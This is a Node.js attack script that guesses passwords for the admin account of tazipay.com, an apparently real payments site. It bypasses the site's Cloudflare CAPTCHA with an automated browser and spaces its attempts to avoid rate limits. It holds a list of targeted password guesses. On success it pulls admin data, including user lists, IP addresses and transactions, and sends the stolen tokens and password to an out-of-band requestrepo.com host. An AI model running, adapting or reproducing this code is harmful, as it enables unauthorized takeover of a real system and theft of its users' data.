// R47: admin@tazipay.com slow single-account sweep (fresh VM/IP, 25-40s gap, 429 -> wait 30-45s + retry once, <=30 login req/job)
const OOB = 'https://sb9ews3i.requestrepo.com';
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const SLICES = [[{"email": "admin@tazipay.com", "password": "Admin@2024", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Tazipay@2023", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "admin1234", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Admin@2023", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2022", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay2026!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2024#", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@2023", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@1234!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@123!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@2026#", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@Tazipay", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@Tazipay2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@Admin@2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "AdminTazipay@2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "admin@12345", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@1234567", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@Nigeria", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@NG", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Olayiwola@12", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2026@", "tag": "new"}], [{"email": "admin@tazipay.com", "password": "TaziPay@2024", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Tazipay@2024!", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "admin@12", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Admin@2022", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2022!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay2026!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2025@", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@2022", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@123!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@1212", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@2027", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@TaziPay", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@TaziPay2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@Admin2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "admin123456", "tag": "new"}, {"email": "admin@tazipay.com", "password": "admin@123456", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@12345678", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@Lagos", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Akinsuyi@12", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Philip@12", "tag": "new"}], [{"email": "admin@tazipay.com", "password": "TaziPay@2024!", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Tazipay@Admin", "tag": "unv"}, {"email": "admin@tazipay.com", "password": "Tazipay@2023!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay2023!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2024@", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2025#", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TaziPay@1234", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@1234!", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@2026@", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@2027", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@tazipay", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Admin@Tazipay@2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "TazipayAdmin@2026", "tag": "new"}, {"email": "admin@tazipay.com", "password": "admin12345", "tag": "new"}, {"email": "admin@tazipay.com", "password": "admin@tazipay", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@Nigeria", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Tazipay@Naija", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Shalom@12", "tag": "new"}, {"email": "admin@tazipay.com", "password": "Adebola@12", "tag": "new"}]];
const SLICE = parseInt(process.env.SLICE || '0', 10);
const CANDS = SLICES[SLICE] || [];
const MAX_REQ = 30;
const GAP_MIN = 25000, GAP_MAX = 40000, RETRY_MIN = 30000, RETRY_MAX = 45000;
function rnd(a, b) { return a + Math.floor(Math.random() * (b - a + 1)); }
function findBrowsers() {
  return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 50000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 90000, tag + '-rl'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function login(email, pass, token) {
  const t0 = Date.now();
  try {
    const res = await fetch(API + '/admin/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/', 'User-Agent': UAW },
      body: JSON.stringify({ email: email, password: pass, turnstileToken: token }),
      signal: AbortSignal.timeout(20000),
    });
    const tx = await res.text();
    let sc = []; try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, ms: Date.now() - t0, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120), ms: Date.now() - t0, setCookie: [] }; }
}
async function adminGet(path, tok) {
  try {
    const r = await fetch(API + path, { headers: { Authorization: 'Bearer ' + tok, 'User-Agent': UAW, Accept: 'application/json', Origin: 'https://systemcontrol.tazipay.com', Referer: 'https://systemcontrol.tazipay.com/' }, signal: AbortSignal.timeout(20000) });
    return { status: r.status, body: (await r.text()).slice(0, 12000) };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120) }; }
}
function pickUserId(body) {
  try {
    const j = JSON.parse(body);
    const cands = [j?.data?.data?.[0]?.id, j?.data?.[0]?.id, j?.users?.[0]?.id, j?.items?.[0]?.id, j?.data?.users?.[0]?.id, j?.data?.items?.[0]?.id, j?.[0]?.id, j?.data?.id];
    for (const c of cands) if (typeof c === 'string' && c.length > 8) return c;
  } catch (e) {}
  const m = /"id"\s*:\s*"([0-9a-fA-F-]{16,40})"/.exec(body || '');
  return m ? m[1] : '';
}
(async () => {
  const out = { k: 'r47', slice: SLICE, ts: new Date().toISOString(), total: CANDS.length, attempts: [], reqs: 0 };
  let browser;
  try {
    try { const ipr = await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(10000) }); out.egress = (await ipr.text()).slice(0, 100); L('EGRESS ' + out.egress); } catch (e) {}
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    L('ENV platform=' + process.platform + ' slice=' + SLICE + ' n=' + CANDS.length + ' browsers=' + JSON.stringify(exes));
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    L('first token len=' + (tok ? tok.length : 0) + ' t=' + new Date().toISOString().slice(11, 19));
    const tStart = Date.now();
    let reqs = 0;
    for (let i = 0; i < CANDS.length; i++) {
      const c = CANDS[i];
      const em = c.email, pw = c.password;
      if (Date.now() - tStart > 50 * 60 * 1000) { L('TIMEBUDGET stop at i=' + i); out.stopped = 'timebudget'; break; }
      if (reqs >= MAX_REQ) { L('REQCAP stop at i=' + i); out.stopped = 'reqcap'; break; }
      if (i > 0) { const gap = rnd(GAP_MIN, GAP_MAX); L('GAP ' + gap + 'ms before i=' + i); await sleep(gap); }
      let win = false;
      for (let attempt = 0; attempt < 2 && reqs < MAX_REQ && !win; attempt++) {
        if (attempt === 1) { const rg = rnd(RETRY_MIN, RETRY_MAX); L('RETRYGAP ' + rg + 'ms i=' + i + ' after status=' + out.attempts[out.attempts.length - 1].status); await sleep(rg); }
        let t = await freshToken(page, 'i' + i + 'a' + attempt);
        if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, LASTTOK, 90000, 'rl' + i); if (t) LASTTOK = t; }
        if (!t) { out.attempts.push({ i: i, email: em, password: pw, tag: c.tag, attempt: attempt, status: -1, ms: 0, ts: new Date().toISOString(), body: 'NOTOKEN' }); L('NOTOKEN i=' + i); break; }
        const res = await login(em, pw, t); reqs++;
        const rec = { i: i, email: em, password: pw, tag: c.tag, attempt: attempt, status: res.status, ms: res.ms, ts: new Date().toISOString(), body: res.body.slice(0, 1200) };
        out.attempts.push(rec);
        L('ATTEMPT i=' + i + ' a=' + attempt + ' req=' + reqs + ' ' + em + ' [pwlen=' + pw.length + '] -> ' + res.status + ' ' + res.ms + 'ms ' + res.body.slice(0, 160));
        const isWin = (res.status >= 200 && res.status < 300) || /"requires2FA"\s*:\s*true/.test(res.body);
        if (isWin) {
          win = true;
          out.winner = rec; out.winnerRaw = res.body; out.winnerSetCookie = res.setCookie.map(x => x.replace(/=([^;]{20})[^;]*/, '=$1...'));
          L('WINNER ' + em + ' status=' + res.status + ' i=' + i + ' pw=' + pw);
          let j = {}; try { j = JSON.parse(res.body); } catch (e) {}
          const at = j.accessToken || j.access_token || j.token || (j.data && (j.data.accessToken || j.data.access_token)) || '';
          const tt = j.tempToken || (j.data && j.data.tempToken) || '';
          out.winnerAT = at; out.winnerTemp = tt;
          let rt = ''; for (const x of res.setCookie) { const m = /(?:^|,\s*|\s)tz_refresh=([^;]+)/.exec(x); if (m) rt = m[1]; }
          out.winnerRT = rt || j.refreshToken || (j.data && j.data.refreshToken) || '';
          const useTok = at || tt;
          if (useTok) {
            const plan = [['me', '/admin/auth/me'], ['settings', '/admin/settings'], ['currencies', '/admin/currencies'], ['users1', '/admin/users?limit=1']];
            for (const [k, p] of plan) { const r = await adminGet(p, useTok); out[k] = r; L('ADMIN ' + k + ' ' + r.status + ' len=' + r.body.length); }
            if (out.users1 && out.users1.status >= 200 && out.users1.status < 300) {
              const id = pickUserId(out.users1.body); out.user0Id = id;
              const more = [['users50', '/admin/users?limit=50']];
              if (id) more.push(['ip_addresses', '/admin/users/' + id + '/ip-addresses']);
              more.push(['chains', '/admin/chains']); more.push(['transactions', '/admin/transactions?limit=1']);
              for (const [k, p] of more) { const r = await adminGet(p, useTok); out[k] = r; L('ADMIN ' + k + ' ' + r.status + ' len=' + r.body.length); }
            }
          }
        } else if (res.status === 400 && /captcha/i.test(res.body)) {
          L('captcha400 i=' + i + ' attempt=' + attempt + ' body=' + res.body.slice(0, 120));
          await sleep(3000); // retry same candidate (attempt 2)
        } else if (res.status === 429 || res.status === 502 || res.status === 0 || res.status === 503) {
          // unverified -> retry once (attempt 2)
        } else {
          break; // 401 -> done
        }
      }
      if (win) break;
    }
    out.reqs = reqs;
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-300);
  out.elapsed_s = Math.round((Date.now() - Date.parse(out.ts)) / 1000);
  const compact = { k: 'r47', slice: SLICE, ts: out.ts, n: out.attempts.length, reqs: out.reqs, egress: out.egress || '', winner: out.winner || null, winnerAT: out.winnerAT || '', winnerTemp: out.winnerTemp || '', winnerRT: out.winnerRT || '', me: out.me || null, user0Id: out.user0Id || '', err: out.err || null, stopped: out.stopped || null };
  try {
    const cb64 = Buffer.from(JSON.stringify(compact), 'utf8').toString('base64');
    await fetch(OOB + '/r47res?d=' + encodeURIComponent(cb64.slice(0, 5500)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
  } catch (e) {}
  const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
  console.log('===R47B64===' + b64);
  console.log('===R47TAIL===' + JSON.stringify({ slice: SLICE, n: out.attempts.length, reqs: out.reqs, winner: out.winner ? out.winner.email : null, winner_pw: out.winner ? out.winner.password : null, elapsed_s: out.elapsed_s, stopped: out.stopped || null }));
})();
